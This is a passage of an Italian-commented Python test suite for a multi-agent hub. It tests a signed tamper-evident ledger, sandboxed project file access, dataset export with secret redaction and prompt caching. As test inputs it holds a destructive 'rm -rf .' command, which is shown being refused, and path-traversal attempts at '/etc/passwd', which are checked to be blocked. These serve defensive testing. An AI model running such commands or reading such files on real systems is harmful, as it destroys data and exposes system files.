# ------------------------------------------------------ poteri del computer


class TestDesktop(HubCase):
    """I tre poteri del computer: parsing e presenza nel prompt."""

    def test_actions_are_read_out_of_a_reply(self):
        text = (
            "Guardo.\n\n```desktop\n"
            '{"azione": "screenshot"}\n'
            '{"azione": "left_click", "coordinate": [10, 20]}\n```'
        )
        actions = desktop.parse(text)
        self.assertEqual([a["azione"] for a in actions], ["screenshot", "left_click"])

    def test_the_protocol_appears_only_when_a_power_is_on(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Controllore")
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        self.assertNotIn("AZIONI DISPONIBILI", fake.calls[0]["system"])

        self.store.set_setting("cap.schermo", permissions.ON)
        fake2 = self.install(FakeProvider())
        self.hub.say_to_agent(agent["id"], "guarda")
        self.assertTrue(_wait_for(lambda: len(fake2.calls) == 1))
        self.assertIn("AZIONI DISPONIBILI", fake2.calls[0]["system"])


# ------------------------------------------------------ todo personale


class TestTodos(unittest.TestCase):
    def setUp(self):
        self.store = _temp_store()
        self.agent = self.store.add_agent(name="Dora")

    def test_an_agent_keeps_its_own_list(self):
        ops = todos.parse('```todo\n{"azione": "aggiungi", "testo": "sistemare il test"}\n```')
        self.assertEqual(len(ops), 1)
        report = todos.apply(self.store, self.agent, ops)
        self.assertIn("fatto", report)
        self.assertIn("sistemare il test", todos.open_text(self.store, self.agent["id"]))

    def test_a_done_item_leaves_the_open_list(self):
        self.store.add_todo(self.agent["id"], "prima")
        self.store.add_todo(self.agent["id"], "seconda")
        ops = todos.parse('```todo\n{"azione": "fatto", "testo": "prima"}\n```')
        todos.apply(self.store, self.agent, ops)
        text = todos.open_text(self.store, self.agent["id"])
        self.assertNotIn("prima", text)
        self.assertIn("seconda", text)


# ------------------------------------------------------ registro firmato


class TestLedger(unittest.TestCase):
    """Il registro che si puo' leggere e non riscrivere di nascosto."""

    def setUp(self):
        self.folder = Path(tempfile.mkdtemp())
        self.log = ledger_module.Ledger(self.folder / "registro.log", key=b"chiave-di-prova")

    def test_it_only_ever_grows(self):
        self.log.write("comandi", "fatto", "operatore", None, "ls")
        first = self.log.path.read_text(encoding="utf-8")
        self.log.write("codice", "fatto", "agente", {"name": "Dora"}, "proponi")
        second = self.log.path.read_text(encoding="utf-8")
        self.assertTrue(second.startswith(first), "la riga vecchia e' ancora identica, in testa")
        self.assertEqual(len(second.strip().splitlines()), 2)

    def test_who_did_it_is_written_down_with_the_model(self):
        self.log.write(
            "comandi",
            "fatto",
            "agente",
            {
                "id": "a1",
                "name": "Dora",
                "provider": "deepseek",
                "model": "deepseek-v4-pro",
            },
            "ls",
        )
        self.log.write("impostazioni", "impostato", "operatore", None, "pausa = True")
        rows = self.log.read()
        agent_row = [r for r in rows if r["actor"] == "agente"][0]
        self.assertEqual(agent_row["actorName"], "Dora")
        self.assertEqual(agent_row["provider"], "deepseek")
        self.assertEqual(agent_row["model"], "deepseek-v4-pro")
        human = [r for r in rows if r["actor"] == "operatore"][0]
        self.assertEqual(human["model"], "", "l'operatore non ha un modello")

    def test_an_untouched_chain_verifies(self):
        for index in range(5):
            self.log.write("prova", "fatto", "operatore", None, f"riga {index}")
        check = self.log.verify()
        self.assertTrue(check["ok"], check)
        self.assertEqual(check["lines"], 5)
        self.assertEqual(check["head"], self.log.head())

    def test_a_changed_word_is_found_at_its_line(self):
        for index in range(4):
            self.log.write("prova", "fatto", "operatore", None, f"riga {index}")
        lines = self.log.path.read_text(encoding="utf-8").splitlines()
        lines[1] = lines[1].replace("riga 1", "riga cambiata")
        self.log.path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        check = self.log.verify()
        self.assertFalse(check["ok"])
        self.assertEqual(check["line"], 2)
        self.assertIn("firma non torna", check["why"])

    def test_a_deleted_line_breaks_the_chain(self):
        for index in range(4):
            self.log.write("prova", "fatto", "operatore", None, f"riga {index}")
        lines = self.log.path.read_text(encoding="utf-8").splitlines()
        del lines[1]
        self.log.path.write_text("\n".join(lines) + "\n", encoding="utf-8")
        check = self.log.verify()
        self.assertFalse(check["ok"])
        self.assertIn("tolto o cambiato", check["why"])

    def test_a_line_added_by_hand_without_the_key_is_caught(self):
        self.log.write("prova", "fatto", "operatore", None, "vera")
        with self.log.path.open("a", encoding="utf-8") as handle:
            handle.write(
                json.dumps(
                    {
                        "seq": 2,
                        "at": time.time(),
                        "actor": "operatore",
                        "actorName": "operatore",
                        "action": "inventata",
                        "outcome": "fatto",
                        "detail": "",
                        "why": "",
                        "prev": self.log.head(),
                        "mac": "0" * 64,
                    }
                )
                + "\n"
            )
        check = self.log.verify()
        self.assertFalse(check["ok"])
        self.assertEqual(check["line"], 2)

    def test_junk_appended_to_the_file_is_reported_not_ignored(self):
        self.log.write("prova", "fatto", "operatore", None, "vera")
        with self.log.path.open("a", encoding="utf-8") as handle:
            handle.write("questa non e' nemmeno una riga valida\n")
        self.assertFalse(self.log.verify()["ok"])
        self.assertTrue(any(r.get("outcome") == "sospetta" for r in self.log.read()))

    def test_the_key_is_made_once_and_kept(self):
        first = ledger_module.Ledger(self.folder / "altro.log")
        second = ledger_module.Ledger(self.folder / "altro.log")
        self.assertEqual(first.key, second.key)
        first.write("prova", "fatto")
        self.assertTrue(second.verify()["ok"] or first.verify()["ok"])


class TestLedgerFromTheStore(unittest.TestCase):
    def test_every_noted_action_reaches_the_signed_register(self):
        folder = Path(tempfile.mkdtemp())
        store = Store(folder / "hub.sqlite3")
        agent = store.add_agent(name="Dora", provider="anthropic", model="claude-sonnet-5")
        store.note_action("comandi", "fatto", agent, "ls")
        store.note_action("impostazioni", "impostato", None, "pausa = True")
        rows = store.ledger.read()
        self.assertEqual(len(rows), 2)
        self.assertEqual({r["actor"] for r in rows}, {"agente", "operatore"})
        self.assertTrue(store.ledger.verify()["ok"])
        store.close()


# -------------------------------------------------------- file e editor


class TestProjectFiles(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp())
        (self.root / "src").mkdir()
        (self.root / "src" / "app.py").write_text("print('ciao')\n", encoding="utf-8")
        (self.root / "note.txt").write_text("prima riga\n", encoding="utf-8")
        (self.root / "data").mkdir()
        (self.root / "data" / "segreto.txt").write_text("chiave", encoding="utf-8")

    def test_the_tree_shows_the_work_and_hides_the_rest(self):
        paths = [row["path"] for row in project_files.tree(self.root)]
        self.assertIn("src/app.py", paths)
        self.assertIn("note.txt", paths)
        self.assertNotIn("data/segreto.txt", paths, "in data ci sono le chiavi, non il lavoro")

    def test_it_reads_any_extension(self):
        for name, body in (
            ("foglio.csv", "a,b\n1,2\n"),
            ("pagina.html", "<b>ciao</b>"),
            ("senza-estensione", "testo"),
        ):
            (self.root / name).write_bytes(body.encode("utf-8"))
            data = project_files.read(self.root, name)
            self.assertFalse(data["binary"], name)
            self.assertEqual(data["text"], body)

    def test_a_binary_file_is_declared_not_mangled(self):
        (self.root / "immagine.png").write_bytes(b"\x89PNG\x00\x00rumore")
        data = project_files.read(self.root, "immagine.png")
        self.assertTrue(data["binary"])
        self.assertEqual(data["text"], "")

    def test_nothing_outside_the_folder_is_reachable(self):
        for attempt in ("../fuori.txt", "/etc/passwd", "data/segreto.txt"):
            with self.assertRaises(project_files.FileError, msg=attempt):
                project_files.read(self.root, attempt)

    def test_saving_refuses_to_overwrite_a_newer_version(self):
        opened = project_files.read(self.root, "note.txt")
        time.sleep(0.01)
        (self.root / "note.txt").write_text("scritto da un agente\n", encoding="utf-8")
        with self.assertRaises(project_files.FileError) as caught:
            project_files.write(self.root, "note.txt", "scritto da me\n", opened["mtime"])
        self.assertIn("e' cambiato", str(caught.exception))
        self.assertEqual(
            (self.root / "note.txt").read_text(encoding="utf-8"),
            "scritto da un agente\n",
        )

    def test_saving_works_when_nobody_else_touched_it(self):
        opened = project_files.read(self.root, "note.txt")
        saved = project_files.write(self.root, "note.txt", "nuova riga\n", opened["mtime"])
        self.assertEqual((self.root / "note.txt").read_text(encoding="utf-8"), "nuova riga\n")
        self.assertGreater(saved["mtime"], 0)

    def test_a_new_file_can_be_created_in_a_new_folder(self):
        project_files.write(self.root, "docs/nuovo.md", "# titolo\n")
        self.assertTrue((self.root / "docs" / "nuovo.md").exists())


class TestWatcher(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp())
        (self.root / "a.txt").write_text("uno", encoding="utf-8")
        self.events: list[dict] = []
        self.watcher = project_files.Watcher(lambda: self.root, self.events.append, interval=0.05)
        self.watcher._snapshot = project_files.snapshot(self.root)

    def test_it_notices_what_an_agent_writes(self):
        (self.root / "b.txt").write_text("due", encoding="utf-8")
        changes = self.watcher.once()
        self.assertEqual(changes, [{"path": "b.txt", "change": "creato"}])
        self.assertEqual(self.events[0]["kind"], "fileChanged")

    def test_it_notices_a_change_and_a_disappearance(self):
        time.sleep(0.02)
        (self.root / "a.txt").write_text("uno piu' lungo", encoding="utf-8")
        self.assertEqual(self.watcher.once(), [{"path": "a.txt", "change": "modificato"}])
        (self.root / "a.txt").unlink()
        self.assertEqual(self.watcher.once(), [{"path": "a.txt", "change": "sparito"}])

    def test_a_quiet_folder_says_nothing(self):
        self.assertEqual(self.watcher.once(), [])
        self.assertEqual(self.events, [])


# ------------------------------------------- materiale per addestrare


class DatasetCase(unittest.TestCase):
    """Un po' di lavoro svolto, poi lo si esporta."""

    def setUp(self):
        self.store = _temp_store()
        self.out = Path(tempfile.mkdtemp())
        self.agent = self.store.add_agent(name="Dora", provider="deepseek", model="deepseek-v4-pro")
        self.thread = "agent:" + self.agent["id"]

    def exchange(self, question: str, answer: str, **extra):
        self.store.add_message(self.thread, "user", "Operatore", question)
        return self.store.add_message(
            self.thread, "agent", "Dora", answer, agent_id=self.agent["id"], **extra
        )


class TestDatasetShapes(DatasetCase):
    def test_a_conversation_becomes_a_training_example(self):
        self.exchange(
            "come si legge un file in python?",
            "Con open() e un blocco with, cosi' si chiude da solo.",
            tokens_in=100,
            tokens_out=40,
            cost_usd=0.002,
        )
        rows = datasets.conversations(self.store)
        self.assertEqual(len(rows), 1)
        self.assertEqual([m["role"] for m in rows[0]["messages"]], ["user", "assistant"])
        self.assertEqual(rows[0]["meta"]["modello"], "deepseek-v4-pro")
        self.assertEqual(rows[0]["meta"]["provider"], "deepseek")
        self.assertEqual(rows[0]["meta"]["costoUsd"], 0.002)

    def test_a_grunt_is_not_an_example(self):
        self.exchange("ok", "ok")
        self.assertEqual(datasets.conversations(self.store), [])

    def test_a_tool_trace_keeps_call_result_and_conclusion(self):
        self.store.add_message(
            self.thread, "user", "Operatore", "quanti file ci sono nella cartella?"
        )
        self.store.add_message(
            self.thread,
            "agent",
            "Dora",
            "Guardo.\n```shell\nls\n```",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread,
            "tool",
            "Dora",
            "$ ls\n[uscito con 0]\na.txt\nb.txt",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread, "agent", "Dora", "Ce ne sono due.", agent_id=self.agent["id"]
        )
        rows = datasets.tool_traces(self.store)
        self.assertEqual(len(rows), 1)
        self.assertIn("ls", rows[0]["chiamata"])
        self.assertIn("a.txt", rows[0]["risultato"])
        self.assertEqual(rows[0]["risposta"], "Ce ne sono due.")
        self.assertTrue(rows[0]["riuscito"])

    def test_a_refused_tool_trace_is_kept_but_marked_as_failed(self):
        self.store.add_message(self.thread, "user", "Operatore", "cancella tutto")
        self.store.add_message(
            self.thread,
            "agent",
            "Dora",
            "```shell\nrm -rf .\n```",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread,
            "tool",
            "Dora",
            "$ rm -rf .\n[RIFIUTATO] non e' consentito",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread, "agent", "Dora", "Non posso.", agent_id=self.agent["id"]
        )
        rows = datasets.tool_traces(self.store)
        self.assertFalse(rows[0]["riuscito"], "un rifiuto e' un esempio, ma di cosa non funziona")

    def test_an_unfinished_trace_teaches_nothing_and_is_dropped(self):
        self.store.add_message(self.thread, "user", "Operatore", "guarda")
        self.store.add_message(
            self.thread, "agent", "Dora", "```shell\nls\n```", agent_id=self.agent["id"]
        )
        self.store.add_message(
            self.thread,
            "tool",
            "Dora",
            "$ ls\n[uscito con 0]",
            agent_id=self.agent["id"],
        )
        self.assertEqual(
            datasets.tool_traces(self.store),
            [],
            "senza la conclusione non e' una traccia completa",
        )

    def test_a_failure_followed_by_a_success_becomes_a_pair(self):
        self.store.add_message(self.thread, "user", "Operatore", "scrivi la funzione")
        self.store.add_message(
            self.thread,
            "error",
            "Dora",
            "servizio non raggiungibile",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread,
            "agent",
            "Dora",
            "def somma(a, b): return a + b",
            agent_id=self.agent["id"],
        )
        rows = datasets.preferences(self.store)
        self.assertEqual(len(rows), 1)
        self.assertIn("def somma", rows[0]["scelto"])
        self.assertIn("non raggiungibile", rows[0]["scartato"])

    def test_the_tests_decide_which_change_was_the_good_one(self):
        self.store.add_proposal(self.agent["id"], "Dora", "mini.py", "a", "b", "la buona", "-a\n+b")
        good = self.store.proposals()[0]
        self.store.update_proposal(good["id"], state="applicata")
        self.store.add_proposal(
            self.agent["id"],
            "Dora",
            "mini.py",
            "a",
            "rotto",
            "la cattiva",
            "-a\n+rotto",
        )
        bad = [p for p in self.store.proposals() if p["state"] == "proposta"][0]
        self.store.update_proposal(bad["id"], state="annullata")

        rows = [r for r in datasets.preferences(self.store) if r["meta"]["fonte"] == "proposte"]
        self.assertEqual(len(rows), 1)
        self.assertIn("+b", rows[0]["scelto"])
        self.assertIn("+rotto", rows[0]["scartato"])
        self.assertIn("test", rows[0]["perche"])

    def test_the_evaluation_file_carries_the_measurable_signals(self):
        self.exchange(
            "sistema il modulo",
            "Fatto.",
            ms=1500,
            cost_usd=0.01,
            tokens_in=900,
            tokens_out=30,
        )
        rows = datasets.evaluation(self.store)
        self.assertEqual(len(rows), 1)
        signals = rows[0]["segnali"]
        self.assertEqual(signals["millisecondi"], 1500)
        self.assertEqual(signals["costoUsd"], 0.01)
        self.assertFalse(signals["qualcosaEFallito"])

    def test_a_task_where_something_failed_is_marked(self):
        self.store.add_message(self.thread, "user", "Operatore", "lancia i test")
        self.store.add_message(
            self.thread,
            "tool",
            "Dora",
            "$ pytest\n[errore] 3 falliti",
            agent_id=self.agent["id"],
        )
        self.store.add_message(
            self.thread,
            "agent",
            "Dora",
            "Tre test falliscono.",
            agent_id=self.agent["id"],
        )
        rows = datasets.evaluation(self.store)
        self.assertTrue(rows[0]["segnali"]["qualcosaEFallito"])


class TestDatasetCleaning(DatasetCase):
    def test_keys_and_tokens_do_not_leave_the_house(self):
        self.exchange(
            "usa questa chiave sk-abcdef1234567890 per il servizio",
            "Ricevuto, uso X-Hub-Token: 9f2c1b4a5e6d7c8b9a0f1e2d3c4b5a69 "
            "e scrivo a mario.rossi@example.com",
        )
        rows = datasets.conversations(self.store)
        blob = json.dumps(rows, ensure_ascii=False)
        self.assertNotIn("sk-abcdef1234567890", blob)
        self.assertNotIn("9f2c1b4a5e6d7c8b9a0f1e2d3c4b5a69", blob)
        self.assertNotIn("mario.rossi@example.com", blob)
        self.assertIn("RIMOSS", blob)

    def test_what_is_not_a_secret_survives_intact(self):
        self.exchange(
            "spiegami la funzione somma nel modulo conti",
            "somma(a, b) restituisce a + b, niente di piu'.",
        )
        rows = datasets.conversations(self.store)
        self.assertIn("somma(a, b) restituisce a + b", rows[0]["messages"][1]["content"])


class TestDatasetExport(DatasetCase):
    def test_it_writes_the_four_files_and_the_manifest(self):
        self.exchange("come si fa?", "Cosi' si fa, spiegato per bene.")
        result = datasets.export(self.store, self.out)
        for name in (
            "sft.jsonl",
            "strumenti.jsonl",
            "preferenze.jsonl",
            "valutazione.jsonl",
            "MANIFESTO.md",
        ):
            self.assertTrue((self.out / name).exists(), name)
        self.assertEqual(result["counts"]["sft"], 1)

        first = json.loads((self.out / "sft.jsonl").read_text(encoding="utf-8").splitlines()[0])
        self.assertEqual(first["meta"]["modello"], "deepseek-v4-pro")

    def test_the_manifest_says_what_is_inside_and_from_whom(self):
        self.exchange("una domanda vera", "una risposta abbastanza lunga da contare")
        datasets.export(self.store, self.out)
        manifest = (self.out / "MANIFESTO.md").read_text(encoding="utf-8")
        self.assertIn("deepseek-v4-pro", manifest)
        self.assertIn("sft.jsonl", manifest)
        self.assertIn("valutazione.jsonl", manifest)
        self.assertIn("ripulitura", manifest)

    def test_only_what_was_asked_for_gets_written(self):
        self.exchange("domanda", "risposta lunga a sufficienza per contare")
        datasets.export(self.store, self.out, kinds=["valutazione"])
        self.assertTrue((self.out / "valutazione.jsonl").exists())
        self.assertFalse((self.out / "sft.jsonl").exists())

    def test_an_empty_hub_produces_empty_files_not_an_error(self):
        result = datasets.export(_temp_store(), self.out)
        self.assertEqual(set(result["counts"].values()), {0})
        self.assertIn(
            "non c'e' ancora abbastanza lavoro",
            (self.out / "MANIFESTO.md").read_text(encoding="utf-8"),
        )

    def test_every_line_is_valid_json(self):
        for index in range(3):
            self.exchange(f"domanda numero {index}", f"risposta numero {index}, abbastanza lunga")
        datasets.export(self.store, self.out)
        for name in ("sft.jsonl", "valutazione.jsonl"):
            for line in (self.out / name).read_text(encoding="utf-8").splitlines():
                json.loads(line)  # alza se una riga non e' valida


# ------------------------------------------------------- prompt caching


class FakeService(ThreadingHTTPServer):
    """A local stand-in for an API: records the payload, answers in SSE."""

    def __init__(self, lines: list[str], json_body: dict | None = None):
        service = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *_args):
                pass

            def do_GET(self):  # noqa: N802
                raw = json.dumps(json_body or {}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

            def do_POST(self):  # noqa: N802
                length = int(self.headers.get("Content-Length") or 0)
                service.payload = json.loads(self.rfile.read(length).decode("utf-8"))
                service.headers_seen = dict(self.headers)
                body = "".join("data: " + line + "\n\n" for line in lines)
                raw = body.encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/event-stream")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

        super().__init__(("127.0.0.1", 0), Handler)
        self.daemon_threads = True
        self.payload: dict = {}
        self.headers_seen: dict = {}
        threading.Thread(target=self.serve_forever, daemon=True).start()

    @property
    def base(self) -> str:
        return f"http://127.0.0.1:{self.server_address[1]}"

    def stop(self) -> None:
        """Ferma il servizio e chiude la socket di ascolto.

        ``shutdown()`` ferma solo il ciclo: la socket resta aperta finche' non
        arriva ``server_close()``, ed e' quella che produceva il
        ``ResourceWarning: unclosed socket`` a fine suite. Qui le due cose
        stanno insieme, cosi' non si puo' dimenticare la seconda.
        """
        self.shutdown()
        self.server_close()


class TestBlocks(unittest.TestCase):
    def test_blocks_and_plain_text_say_the_same_thing(self):
        blocks = [
            {"text": "uno\n\n"},
            {"text": "due\n\n", "cache": True},
            {"text": "tre"},
        ]
        self.assertEqual(providers.text_of(blocks), "uno\n\ndue\n\ntre")
        self.assertEqual(providers.text_of("gia' testo"), "gia' testo")
        self.assertEqual(len(providers.blocks_of("gia' testo")), 1)

    def test_an_empty_block_is_dropped(self):
        self.assertEqual(providers.blocks_of([{"text": ""}, {"text": "x"}]), [{"text": "x"}])

    def test_only_the_marked_block_becomes_a_breakpoint(self):
        messages = [
            {
                "role": "user",
                "content": [
                    {"text": "vecchio"},
                    {"text": "stabile", "cache": True},
                    {"text": "coda che cambia"},
                ],
            }
        ]
        shaped = providers._anthropic_messages(messages, cache=True)
        marks = [b.get("cache_control") for b in shaped[0]["content"]]
        self.assertEqual(marks, [None, {"type": "ephemeral"}, None])

    def test_a_short_prompt_is_not_worth_caching(self):
        short = [{"role": "user", "content": "ciao"}]
        self.assertFalse(providers._worth_caching("sistema", short))
        long = [{"role": "user", "content": "x" * providers.CACHE_MIN_CHARS}]
        self.assertTrue(providers._worth_caching("", long))

    def test_no_breakpoint_is_asked_for_when_caching_is_off(self):
        messages = [{"role": "user", "content": [{"text": "x", "cache": True}]}]
        shaped = providers._anthropic_messages(messages, cache=False)
        self.assertNotIn("cache_control", shaped[0]["content"][0])


class TestProviderOverHttp(unittest.TestCase):
    """The two API providers against a local service that records the payload."""

    def test_anthropic_asks_for_a_breakpoint_and_counts_the_cache(self):
        service = FakeService(
            [
                json.dumps(
                    {
                        "type": "message_start",
                        "message": {
                            "usage": {
                                "input_tokens": 10,
                                "cache_read_input_tokens": 100,
                                "cache_creation_input_tokens": 5,
                            }
                        },
                    }
                ),
                json.dumps({"type": "content_block_delta", "delta": {"text": "ciao"}}),
                json.dumps({"type": "message_delta", "usage": {"output_tokens": 7}}),
            ]
        )
        agent = {
            "kind": "api",
            "provider": "anthropic",
            "model": "claude-sonnet-5",
            "baseUrl": service.base,
        }
        messages = [
            {
                "role": "user",
                "content": [
                    {"text": "x" * 5000, "cache": True},
                    {"text": " e la coda"},
                ],
            }
        ]
        chunks = []
        usage = providers.run(
            agent,
            "sk-test",
            "sistema",
            messages,
            lambda t, channel="text": chunks.append(t),
        )
        self.assertEqual("".join(chunks), "ciao")
        self.assertEqual(usage["cacheRead"], 100)
        self.assertEqual(usage["cacheWrite"], 5)
        self.assertEqual(
            usage["tokensIn"],
            115,
            "what was read from cache was still context: it counts",
        )
        self.assertEqual(usage["tokensOut"], 7)
        blocks = service.payload["messages"][0]["content"]
        self.assertEqual(blocks[0].get("cache_control"), {"type": "ephemeral"})
        self.assertNotIn("cache_control", blocks[1])
        sent_headers = {k.lower(): v for k, v in service.headers_seen.items()}
        self.assertEqual(sent_headers.get("anthropic-version"), "2023-06-01")
        service.stop()

    def test_a_long_system_prompt_gets_its_own_cache_breakpoint(self):
        service = FakeService(
            [json.dumps({"type": "content_block_delta", "delta": {"text": "ok"}})]
        )
        agent = {
            "kind": "api",
            "provider": "anthropic",
            "model": "claude-sonnet-5",
            "baseUrl": service.base,
        }
        system = "regole stabili " * 400
        providers.run(
            agent,
            "sk-test",
            system,
            [{"role": "user", "content": [{"text": "domanda breve"}]}],
            lambda *_: None,
        )
        self.assertEqual(
            service.payload["system"],
            [{"type": "text", "text": system, "cache_control": {"type": "ephemeral"}}],
        )
        service.stop()
        refused = FakeService(
            [json.dumps({"type": "content_block_delta", "delta": {"text": "ok"}})]
        )
        providers.run(
            dict(agent, baseUrl=refused.base, params={"cache": False}),
            "sk-test",
            system,
            [{"role": "user", "content": [{"text": "domanda breve"}]}],
            lambda *_: None,
        )
        self.assertEqual(refused.payload["system"], system, "un agente puo' rifiutare la cache")
        refused.stop()

    def test_a_short_anthropic_prompt_carries_no_breakpoint(self):
        service = FakeService(
            [json.dumps({"type": "content_block_delta", "delta": {"text": "ok"}})]
        )
        agent = {
            "kind": "api",
            "provider": "anthropic",
            "model": "claude-sonnet-5",
            "baseUrl": service.base,
        }
        providers.run(
            agent,
            "sk-test",
            "corto",
            [{"role": "user", "content": [{"text": "ciao", "cache": True}]}],
            lambda *_: None,
        )
        self.assertNotIn("cache_control", service.payload["messages"][0]["content"][0])
        service.stop()

    def test_an_agent_can_refuse_caching(self):
        service = FakeService(
            [json.dumps({"type": "content_block_delta", "delta": {"text": "ok"}})]
        )
        agent = {
            "kind": "api",
            "provider": "anthropic",
            "model": "claude-sonnet-5",
            "baseUrl": service.base,
            "params": {"cache": False},
        }
        providers.run(
            agent,
            "sk-test",
            "sistema",
            [{"role": "user", "content": [{"text": "y" * 5000, "cache": True}]}],
            lambda *_: None,
        )
        self.assertNotIn("cache_control", service.payload["messages"][0]["content"][0])
        service.stop()

    def test_an_openai_service_receives_plain_text_and_reports_its_cache(self):
        service = FakeService(
            [
                json.dumps({"choices": [{"delta": {"content": "ciao"}}]}),
                json.dumps(
                    {
                        "usage": {
                            "prompt_tokens": 50,
                            "completion_tokens": 5,
                            "prompt_cache_hit_tokens": 40,
                        }
                    }
                ),
                "[DONE]",
            ]
        )
        agent = {
            "kind": "api",
            "provider": "deepseek",
            "model": "deepseek-v4-pro",
            "baseUrl": service.base,
        }
        usage = providers.run(
            agent,
            "sk-test",
            "sistema",
            [
                {
                    "role": "user",
                    "content": [{"text": "uno\n\n", "cache": True}, {"text": "due"}],
                }
            ],
            lambda *_: None,
        )
        self.assertEqual(usage["cacheRead"], 40)
        sent = service.payload["messages"][-1]["content"]
        self.assertEqual(
            sent,
            "uno\n\ndue",
            "a service without breakpoints must receive the very"
            " same bytes as before, or its own cache misses",
        )
        self.assertTrue(service.payload["stream_options"]["include_usage"])
        service.stop()

    def test_openrouter_cached_tokens_use_the_other_name(self):
        service = FakeService(
            [
                json.dumps({"choices": [{"delta": {"content": "ok"}}]}),
                json.dumps(
                    {
                        "usage": {
                            "prompt_tokens": 9,
                            "completion_tokens": 1,
                            "prompt_tokens_details": {"cached_tokens": 7},
                            "cost": 0.0021,
                        }
                    }
                ),
            ]
        )
        agent = {
            "kind": "api",
            "provider": "openrouter",
            "model": "x",
            "baseUrl": service.base,
        }
        usage = providers.run(
            agent, "sk-test", "", [{"role": "user", "content": "x"}], lambda *_: None
        )
        self.assertEqual(usage["cacheRead"], 7)
        self.assertAlmostEqual(usage["costUsd"], 0.0021)
        service.stop()


class TestCacheStability(HubCase):
    """The property that makes a cache useful: the opening bytes do not move."""

    def test_two_turns_of_a_room_share_the_same_opening_blocks(self):
        fake = self.install(
            FakeProvider(reply=lambda agent, messages: f"battuta di {agent['name']}")
        )
        first = self.store.add_agent(name="Bruno")
        second = self.store.add_agent(name="Dora")
        room = self.store.add_room("Sala")
        self.store.set_room_members(room["id"], [first["id"], second["id"]])
        self.hub.room_say(room["id"], "partiamo")
        self.hub.room_turn(room["id"], rounds=2)
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 4))

        def texts(content):
            return [b["text"] for b in content]

        # Il marcatore si sposta in avanti a ogni turno, il testo no: e' il
        # testo a dover restare identico perche' il prefisso sia riconosciuto.
        bruno_first = fake.calls[0]["messages"][0]["content"]
        bruno_again = fake.calls[2]["messages"][0]["content"]
        shared = texts(bruno_first)[:-1]  # tutto tranne la coda "tocca a te"
        self.assertEqual(
            texts(bruno_again)[: len(shared)],
            shared,
            "the second turn must start with the first turn's very"
            " blocks, or nothing can be read from cache",
        )
        self.assertGreater(len(bruno_again), len(bruno_first), "and it must have grown at the end")

    def test_the_breakpoint_sits_before_the_part_that_changes(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Solo")
        room = self.store.add_room("Sala")
        self.store.set_room_members(room["id"], [agent["id"]])
        self.hub.room_say(room["id"], "ciao")
        self.hub.room_turn(room["id"], rounds=1)
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        content = fake.calls[0]["messages"][0]["content"]
        marked = [index for index, b in enumerate(content) if b.get("cache")]
        self.assertEqual(
            marked,
            [len(content) - 2],
            "the breakpoint belongs on the last stable block, with the volatile tail after it",
        )

    def test_a_private_turn_marks_the_newest_message(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora")
        self.hub.say_to_agent(agent["id"], "prima")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1))
        sent = fake.calls[0]["messages"]
        self.assertTrue(sent[-1]["content"][0].get("cache"))

    def test_what_came_from_cache_is_written_down(self):
        self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.assertEqual(self.store.messages(thread)[-1]["cacheRead"], 11)
        self.assertEqual(self.store.totals()["cacheRead"], 11)


# ------------------------------------------------------------- missione


class ScriptedBoss:
    """A director that says what the script says, turn after turn."""

    def __init__(self, script: list[str], worker_reply: str = "fatto"):
        self.script = list(script)
        self.worker_reply = worker_reply
        self.calls: list[dict] = []
        self.boss_turns = 0

    def __call__(
        self,
        agent,
        secret,
        system,
        messages,
        on_chunk,
        cancelled=lambda: False,
        register=lambda _p: None,
    ):
        self.calls.append({"agent": agent["name"], "system": system, "messages": messages})
        if agent.get("params", {}).get("boss"):
            line = (
                self.script[self.boss_turns]
                if self.boss_turns < len(self.script)
                else "non so piu' che fare"
            )
            self.boss_turns += 1
            on_chunk(line)
        else:
            on_chunk(f"{self.worker_reply} ({agent['name']})")
        return {"tokensIn": 5, "tokensOut": 5}


def action_block(actions) -> str:
    return "Procedo.\n\n```hub\n" + json.dumps(actions, ensure_ascii=False) + "\n```"


class TestActionParsing(unittest.TestCase):
    def test_a_block_of_actions_is_read_out_of_ordinary_prose(self):
        text = (
            "Penso che servano due agenti.\n\n```hub\n"
            '[{"azione": "crea_agente", "nome": "Dora"}]\n```\nEcco.'
        )
        self.assertEqual(
            mission_module.parse_actions(text),
            [{"azione": "crea_agente", "nome": "Dora"}],
        )

    def test_a_single_object_and_a_plain_json_fence_both_work(self):
        self.assertEqual(
            mission_module.parse_actions('```json\n{"azione": "fine"}\n```'),
            [{"azione": "fine"}],
        )
        self.assertEqual(
            mission_module.parse_actions('```\n{"azione": "fine"}\n```'),
            [{"azione": "fine"}],
        )

    def test_talking_without_acting_is_not_an_action(self):
        self.assertEqual(mission_module.parse_actions("Ci penso su."), [])

    def test_broken_json_is_ignored_instead_of_guessed(self):
        self.assertEqual(
            mission_module.parse_actions('```hub\n{"azione": "crea_agente",}\n```'), []
        )

    def test_an_object_without_an_action_is_dropped(self):
        self.assertEqual(mission_module.parse_actions('```hub\n[{"nome": "Dora"}]\n```'), [])


class MissionCase(HubCase):
    def boss_agent(self, name: str = "Capo") -> dict:
        return self.store.add_agent(
            name=name,
